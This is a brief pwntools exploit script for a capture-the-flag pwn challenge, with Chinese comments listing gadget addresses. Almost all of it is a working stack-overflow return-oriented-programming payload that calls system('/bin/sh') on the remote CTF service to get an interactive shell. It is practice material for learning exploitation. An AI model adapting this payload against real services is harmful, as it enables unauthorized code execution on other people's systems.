from pwn import *
context(log_level = 'debug')
q = remote("28d8d34821de897b813259c2.tcp-ctf2.dasctf.com", 9999, ssl=True, sni="28d8d34821de897b813259c2.tcp-ctf2.dasctf.com")

# LOAD:00000000004003B4	00000007	C	system  这个地址不能用, 我们必须去 地址或者函数 里面找能用的 
# _system	.plt	00000000004004C0	00000006			R	.	.	.	.	.	.	T	.	.
# .data:0000000000600A90	00000008	C	/bin/sh
# 0x00000000004006b3 : pop rdi ; ret
# 0x00000000004004a1 : ret

pop_rdi_ = 0x4006b3
ret_ = 0x4004a1
system_ = 0x4004C0
bin_sh_ = 0x600A90

payload = b'a' * (128 + 0x8) + p64(pop_rdi_) + p64(bin_sh_) + p64(system_)
q.sendline(payload)
q.interactive()